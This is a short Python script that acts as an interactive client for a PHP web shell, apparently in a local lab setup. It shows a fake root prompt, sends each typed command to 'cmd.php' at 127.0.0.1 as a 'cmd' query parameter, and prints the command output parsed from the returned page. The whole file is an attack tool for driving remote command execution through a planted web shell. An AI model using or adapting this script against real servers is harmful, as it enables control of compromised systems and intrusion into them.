import  requests
from bs4 import BeautifulSoup

# http://127.0.0.1/cmd.php?cmd=id
url = 'http://127.0.0.1/cmd.php'

while True:
    cmd = input('[root@localhost ~]$ ')
    params = {'cmd': cmd}
    resq = requests.get(url, params=params)
    soup = BeautifulSoup(resq.content, 'html.parser')
    print(soup.pre.string)